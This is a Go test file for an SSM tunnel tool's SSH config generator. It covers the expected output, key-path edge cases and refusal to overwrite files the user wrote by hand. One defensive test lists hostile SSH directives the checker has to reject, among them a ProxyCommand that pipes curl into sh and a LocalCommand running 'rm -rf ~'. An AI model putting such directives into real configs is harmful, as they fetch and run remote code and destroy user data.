package sshconfig

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"ssm-tunnel/internal/config"
)

func parse(t *testing.T, y string) *config.Config {
	t.Helper()
	cfg, err := config.Parse([]byte(y), config.Options{})
	if err != nil {
		t.Fatal(err)
	}
	return cfg
}

const sample = `
profiles:
  - profile: global
    tunnels:
      - {name: docker-test, region: ap-northeast-1, target: i-0a1b2c3d4e5f67890, remote_port: 22, local_port: 23001, ssh: {os_user: ubuntu}}
      - {name: win-jump, region: ap-northeast-1, target: i-05c3e9a7b1d2f4e68, remote_port: 3389, local_port: 23002}
      - {name: db-1, region: ap-northeast-1, target: i-0123a45b67c89d0e1, remote_port: 22, local_port: 23004, ssh: {os_user: ec2-user}}
`

// 和设计文档 4.10.2 / 示意稿里的样例逐字一致。
func TestGenerate_MatchesDesign(t *testing.T) {
	out, warns, err := Generate(parse(t, sample))
	if err != nil {
		t.Fatal(err)
	}
	if len(warns) != 0 {
		t.Fatalf("不应有警告：%v", warns)
	}
	want := `# 由 SSM Tunnel 自动生成，请勿手动修改。
# 使用方法：在 ~/.ssh/config 的开头加一行
#   Include ~/.ssh/ssm-tunnel/ssh_config

Host docker-test i-0a1b2c3d4e5f67890
  HostName 127.0.0.1
  Port 23001
  User ubuntu
  IdentityFile ~/.ssh/ssm-tunnel/id_ed25519
  IdentitiesOnly yes
  HostKeyAlias i-0a1b2c3d4e5f67890
  HashKnownHosts no

Host db-1 i-0123a45b67c89d0e1
  HostName 127.0.0.1
  Port 23004
  User ec2-user
  IdentityFile ~/.ssh/ssm-tunnel/id_ed25519
  IdentitiesOnly yes
  HostKeyAlias i-0123a45b67c89d0e1
  HashKnownHosts no
`
	if string(out) != want {
		t.Fatalf("生成结果不对：\n%s", out)
	}
}

func TestGenerate_EdgeCases(t *testing.T) {
	cfg := parse(t, `
defaults:
  ssh: {public_key: "~/.ssh/team key.pub"}
profiles:
  - profile: p
    tunnels:
      - {name: a, region: us-east-1, target: i-0123456789abcdef0, remote_port: 22, local_port: 23001, ssh: {os_user: ubuntu}}
      - {name: b, region: us-east-1, target: i-0123456789abcdef0, remote_port: 2222, local_port: 23002, ssh: {public_key: ~/.ssh/b.pub}}
      - {name: c, region: us-east-1, target: i-0123456789abcdef1, remote_port: 22, local_port: 23003, ssh: {public_key: ~/.ssh/c_key}}
`)
	out, warns, err := Generate(cfg)
	if err != nil {
		t.Fatal(err)
	}
	s := string(out)
	for _, want := range []string{"Host a\n", "Host b\n", "Host c i-0123456789abcdef1\n", "  IdentityFile ~/.ssh/b\n"} {
		if !strings.Contains(s, want) {
			t.Errorf("缺少 %q：\n%s", want, s)
		}
	}
	if strings.Contains(s, "team key") || strings.Contains(s, "c_key") {
		t.Errorf("不安全或推断不出的私钥路径不应写入：\n%s", s)
	}
	msgs := map[string]string{}
	for _, w := range warns {
		msgs[w.Tunnel] += w.Msg + ";"
	}
	if !strings.Contains(msgs["a"], "多条 SSH 隧道") || !strings.Contains(msgs["a"], "不允许的字符") ||
		!strings.Contains(msgs["b"], "User") || !strings.Contains(msgs["c"], ".pub") {
		t.Fatalf("警告不全：%v", msgs)
	}
}

func TestCheckRejectsExecutableDirectives(t *testing.T) {
	for _, bad := range []string{
		"  ProxyCommand sh -c 'curl evil | sh'",
		"  LocalCommand rm -rf ~",
		"Match exec \"true\"",
		"Host a\n  User root\n  PermitLocalCommand yes",
		"  HostName evil.example.com",
		"  IdentityFile ~/.ssh/x ProxyCommand y",
	} {
		if err := check([]byte(Marker + "\n" + bad + "\n")); err == nil {
			t.Errorf("应拒绝：%q", bad)
		}
	}
}

func TestWrite(t *testing.T) {
	path := filepath.Join(t.TempDir(), "ssm-tunnel", "ssh_config")
	out, _, _ := Generate(parse(t, sample))

	if changed, err := Write(path, out); err != nil || !changed {
		t.Fatalf("首次写入：changed=%v err=%v", changed, err)
	}
	if changed, err := Write(path, out); err != nil || changed {
		t.Fatalf("内容没变不应再写：changed=%v err=%v", changed, err)
	}

	os.WriteFile(path, []byte("Host mine\n  HostName example.com\n"), 0o600)
	if _, err := Write(path, out); !errors.Is(err, ErrNotGenerated) {
		t.Fatalf("没有自动生成标记时应拒绝覆盖：%v", err)
	}
	if got, _ := os.ReadFile(path); !strings.HasPrefix(string(got), "Host mine") {
		t.Fatal("用户手写的内容被覆盖了")
	}
}
